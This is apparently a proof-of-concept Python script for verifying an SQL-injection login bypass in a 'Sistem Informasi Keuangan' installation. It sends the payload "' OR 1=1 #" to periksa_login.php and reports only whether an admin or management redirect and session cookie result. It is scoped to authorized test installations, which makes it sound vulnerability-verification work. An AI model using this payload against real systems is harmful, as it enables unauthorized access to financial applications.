#!/usr/bin/env python3
"""Check one authorized Sistem Informasi Keuangan installation for login bypass.

Example:
    python repro.py http://localhost:8000

The script sends one crafted login POST and reports only the redirect category
and whether the response sets a session cookie. It does not follow redirects,
access protected pages, enumerate targets, or print cookie values.
"""

from __future__ import annotations

import argparse
import http.client
import urllib.parse


PAYLOAD = "' OR 1=1 #"
TIMEOUT = 10


def check(base_url: str) -> tuple[int, str, bool]:
    parsed = urllib.parse.urlsplit(base_url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise ValueError("base_url must be a full http:// or https:// URL")
    if parsed.username or parsed.password or parsed.query or parsed.fragment:
        raise ValueError("base_url must not contain credentials, query, or fragment")

    path = parsed.path.rstrip("/") + "/periksa_login.php"
    form = urllib.parse.urlencode({"username": PAYLOAD, "password": "example"})
    body = form.encode("ascii")
    connection_type = (
        http.client.HTTPSConnection if parsed.scheme == "https" else http.client.HTTPConnection
    )
    connection = connection_type(parsed.hostname, parsed.port, timeout=TIMEOUT)
    try:
        connection.request(
            "POST",
            path,
            body=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        response = connection.getresponse()
        status = response.status
        location = response.getheader("Location", "")
        has_session = any(
            key.lower() == "set-cookie" and value.lower().startswith("phpsessid=")
            for key, value in response.getheaders()
        )
        response.read(0)
    finally:
        connection.close()

    redirect_path = urllib.parse.urlsplit(urllib.parse.urljoin(base_url, location)).path
    if redirect_path.rstrip("/").endswith("/admin"):
        redirect = "admin"
    elif redirect_path.rstrip("/").endswith("/manajemen"):
        redirect = "manajemen"
    else:
        redirect = "other"
    return status, redirect, has_session


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("base_url", help="Base URL of your authorized test installation")
    args = parser.parse_args()
    try:
        status, redirect, has_session = check(args.base_url)
    except (ValueError, OSError, http.client.HTTPException) as exc:
        parser.error(str(exc))
    print("HTTP status: %s" % status)
    print("Redirect category: %s" % redirect)
    print("Session cookie set: %s" % ("yes" if has_session else "no"))
    print(
        "Potential bypass observed: %s"
        % ("yes" if status in (301, 302, 303, 307, 308)
           and redirect in ("admin", "manajemen") and has_session else "no")
    )


if __name__ == "__main__":
    main()
